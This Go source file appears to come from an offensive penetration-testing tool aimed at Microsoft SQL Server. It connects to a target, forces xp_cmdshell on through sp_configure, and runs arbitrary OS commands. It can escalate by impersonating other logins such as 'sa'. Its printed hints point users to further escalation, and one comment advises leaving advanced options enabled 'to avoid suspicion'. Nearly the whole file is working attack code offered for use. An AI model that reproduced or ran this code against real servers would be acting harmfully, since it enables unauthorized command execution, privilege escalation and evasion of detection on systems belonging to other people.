package mssql

import (
	"database/sql"
	"fmt"
	"strings"

	"github.com/stingrai-io/stingad/internal/output"
)

// ExecuteCommand executes an OS command via xp_cmdshell
func ExecuteCommand(hostname, command string) (*CommandResult, error) {
	output.PrintHeader("MSSQL Command Execution")
	output.PrintInfo("Target: %s", hostname)
	output.PrintInfo("Command: %s", command)
	output.Print("")

	// Step 1: Connect
	output.PrintInfo("Step 1: Connecting to MSSQL server...")
	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return nil, fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	currentUser, _, _, _ := getCurrentContext(conn)
	output.PrintSuccess("Connected as: %s", currentUser)

	// Step 2: Check xp_cmdshell status
	output.Print("")
	output.PrintInfo("Step 2: Checking xp_cmdshell status...")
	enabled, err := CheckXPCmdshellStatus(conn)
	if err != nil {
		return nil, fmt.Errorf("failed to check xp_cmdshell: %w", err)
	}

	if enabled {
		output.PrintSuccess("xp_cmdshell is enabled")
	} else {
		output.PrintWarning("xp_cmdshell is disabled, attempting to enable...")

		if err := EnableXPCmdshell(conn); err != nil {
			isPermError, _, msg := parseSQLError(err)
			if isPermError {
				output.PrintError("Permission denied to enable xp_cmdshell")
				output.Print("")
				output.PrintWarning("Possible solutions:")
				output.PrintInfo("  1. Use impersonation: --impersonate sa")
				output.PrintInfo("  2. Find impersonatable logins: stingad mssql-impersonate --target %s", hostname)
				output.PrintInfo("  3. Use linked server with higher privileges")
				return nil, fmt.Errorf("insufficient privileges: %s", msg)
			}
			return nil, fmt.Errorf("failed to enable xp_cmdshell: %w", err)
		}

		output.PrintSuccess("xp_cmdshell enabled successfully")
	}

	// Step 3: Execute command
	output.Print("")
	output.PrintInfo("Step 3: Executing command...")

	outputLines, err := executeXPCmdshell(conn, command)
	if err != nil {
		return nil, fmt.Errorf("execution failed: %w", err)
	}

	output.Print("")
	output.PrintHeader("Command Output")
	for _, line := range outputLines {
		if line != "" {
			output.Print("%s", line)
		}
	}

	output.Print("")
	output.PrintSuccess("Command executed successfully")

	return &CommandResult{
		Output:     outputLines,
		Success:    true,
		ExecutedAs: currentUser,
	}, nil
}

// ExecuteCommandWithImpersonation executes command after impersonating
func ExecuteCommandWithImpersonation(hostname, command, impersonateAs string) (*CommandResult, error) {
	output.PrintHeader("MSSQL Command Execution (with Impersonation)")
	output.PrintInfo("Target: %s", hostname)
	output.PrintInfo("Impersonate As: %s", impersonateAs)
	output.PrintInfo("Command: %s", command)
	output.Print("")

	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return nil, fmt.Errorf("connection failed: %w", err)
	}
	defer conn.Close()

	currentUser, _, _, _ := getCurrentContext(conn)
	output.PrintSuccess("Connected as: %s", currentUser)

	// Step 1: Impersonate
	output.Print("")
	output.PrintInfo("Step 1: Impersonating as %s...", impersonateAs)

	if err := executeAsLogin(conn, impersonateAs); err != nil {
		isPermError, _, msg := parseSQLError(err)
		if isPermError {
			return nil, fmt.Errorf("impersonation failed (permission denied): %s", msg)
		}
		return nil, fmt.Errorf("impersonation failed: %w", err)
	}

	// Verify impersonation
	newUser, _, _, _ := getCurrentContext(conn)
	output.PrintSuccess("Now executing as: %s", newUser)

	// Step 2: Check/Enable xp_cmdshell
	output.Print("")
	output.PrintInfo("Step 2: Checking xp_cmdshell status...")
	enabled, err := CheckXPCmdshellStatus(conn)
	if err != nil {
		revertImpersonation(conn)
		return nil, fmt.Errorf("failed to check xp_cmdshell: %w", err)
	}

	if !enabled {
		output.PrintWarning("xp_cmdshell is disabled, attempting to enable...")
		if err := EnableXPCmdshell(conn); err != nil {
			revertImpersonation(conn)
			return nil, fmt.Errorf("failed to enable xp_cmdshell: %w", err)
		}
		output.PrintSuccess("xp_cmdshell enabled")
	} else {
		output.PrintSuccess("xp_cmdshell is enabled")
	}

	// Step 3: Execute command
	output.Print("")
	output.PrintInfo("Step 3: Executing command...")

	outputLines, err := executeXPCmdshell(conn, command)
	if err != nil {
		revertImpersonation(conn)
		return nil, fmt.Errorf("execution failed: %w", err)
	}

	output.Print("")
	output.PrintHeader("Command Output")
	for _, line := range outputLines {
		if line != "" {
			output.Print("%s", line)
		}
	}

	// Revert impersonation
	revertImpersonation(conn)

	output.Print("")
	output.PrintSuccess("Command executed successfully")

	return &CommandResult{
		Output:     outputLines,
		Success:    true,
		ExecutedAs: impersonateAs,
	}, nil
}

// executeXPCmdshell executes a command via xp_cmdshell
func executeXPCmdshell(conn *Connection, command string) ([]string, error) {
	// Sanitize command (escape single quotes)
	sanitized := sanitizeCommand(command)

	query := fmt.Sprintf("EXEC master..xp_cmdshell '%s'", sanitized)

	output.PrintVerbose("SQL Query: %s", query)

	rows, err := conn.Query(query)
	if err != nil {
		return nil, err
	}
	defer rows.Close()

	var outputLines []string
	for rows.Next() {
		var line sql.NullString
		if err := rows.Scan(&line); err != nil {
			continue
		}
		if line.Valid {
			outputLines = append(outputLines, line.String)
		}
	}

	return outputLines, nil
}

// EnableXPCmdshell enables xp_cmdshell on target server
func EnableXPCmdshell(conn *Connection) error {
	// Enable advanced options
	if err := enableAdvancedOptions(conn); err != nil {
		return err
	}

	// Enable xp_cmdshell
	if err := configureXPCmdshell(conn, true); err != nil {
		return err
	}

	return nil
}

// DisableXPCmdshell disables xp_cmdshell (cleanup)
func DisableXPCmdshell(conn *Connection) error {
	// Disable xp_cmdshell
	if err := configureXPCmdshell(conn, false); err != nil {
		return err
	}

	// Optionally disable advanced options
	// (Usually left enabled to avoid suspicion)

	return nil
}

// enableAdvancedOptions enables advanced options (required to configure xp_cmdshell)
func enableAdvancedOptions(conn *Connection) error {
	query := "EXEC sp_configure 'show advanced options', 1; RECONFIGURE;"
	output.PrintVerbose("Enabling advanced options...")

	_, err := conn.conn.Exec(query)
	if err != nil {
		return fmt.Errorf("failed to enable advanced options: %w", err)
	}

	return nil
}

// configureXPCmdshell enables or disables xp_cmdshell
func configureXPCmdshell(conn *Connection, enable bool) error {
	value := 0
	if enable {
		value = 1
	}

	query := fmt.Sprintf("EXEC sp_configure 'xp_cmdshell', %d; RECONFIGURE;", value)

	action := "disable"
	if enable {
		action = "enable"
	}
	output.PrintVerbose("Attempting to %s xp_cmdshell...", action)

	_, err := conn.conn.Exec(query)
	if err != nil {
		return fmt.Errorf("failed to %s xp_cmdshell: %w", action, err)
	}

	return nil
}

// executeAsLogin impersonates a SQL Server login
func executeAsLogin(conn *Connection, loginName string) error {
	// Sanitize login name
	sanitized := sanitizeCommand(loginName)

	stmt := fmt.Sprintf("EXECUTE AS LOGIN = '%s'", sanitized)
	output.PrintVerbose("SQL: %s", stmt)

	_, err := conn.conn.Exec(stmt)
	return err
}

// revertImpersonation reverts impersonation to original user
func revertImpersonation(conn *Connection) error {
	stmt := "REVERT"
	output.PrintVerbose("SQL: %s", stmt)

	_, err := conn.conn.Exec(stmt)
	if err != nil {
		output.PrintWarning("Failed to revert impersonation: %v", err)
		return err
	}

	return nil
}

// ExecuteQuery executes a custom SQL query (for advanced users)
func ExecuteQuery(hostname, query string) (*CommandResult, error) {
	conn, err := Connect(hostname, 1433, "master")
	if err != nil {
		return nil, err
	}
	defer conn.Close()

	output.PrintVerbose("Executing query: %s", query)

	// Check if it's a SELECT query
	trimmed := strings.TrimSpace(strings.ToUpper(query))
	if strings.HasPrefix(trimmed, "SELECT") {
		// SELECT query - return results
		rows, err := conn.Query(query)
		if err != nil {
			return nil, err
		}
		defer rows.Close()

		// Get column names
		columns, err := rows.Columns()
		if err != nil {
			return nil, err
		}

		var results []string
		results = append(results, strings.Join(columns, " | "))

		// Read all rows
		values := make([]interface{}, len(columns))
		valuePtrs := make([]interface{}, len(columns))
		for i := range values {
			valuePtrs[i] = &values[i]
		}

		for rows.Next() {
			if err := rows.Scan(valuePtrs...); err != nil {
				continue
			}

			row := make([]string, len(columns))
			for i, val := range values {
				if val != nil {
					row[i] = fmt.Sprintf("%v", val)
				} else {
					row[i] = "NULL"
				}
			}
			results = append(results, strings.Join(row, " | "))
		}

		return &CommandResult{
			Output:  results,
			Success: true,
		}, nil
	} else {
		// Non-SELECT query - just execute
		result, err := conn.conn.Exec(query)
		if err != nil {
			return nil, err
		}

		rowsAffected, _ := result.RowsAffected()
		return &CommandResult{
			Output:  []string{fmt.Sprintf("Rows affected: %d", rowsAffected)},
			Success: true,
		}, nil
	}
}
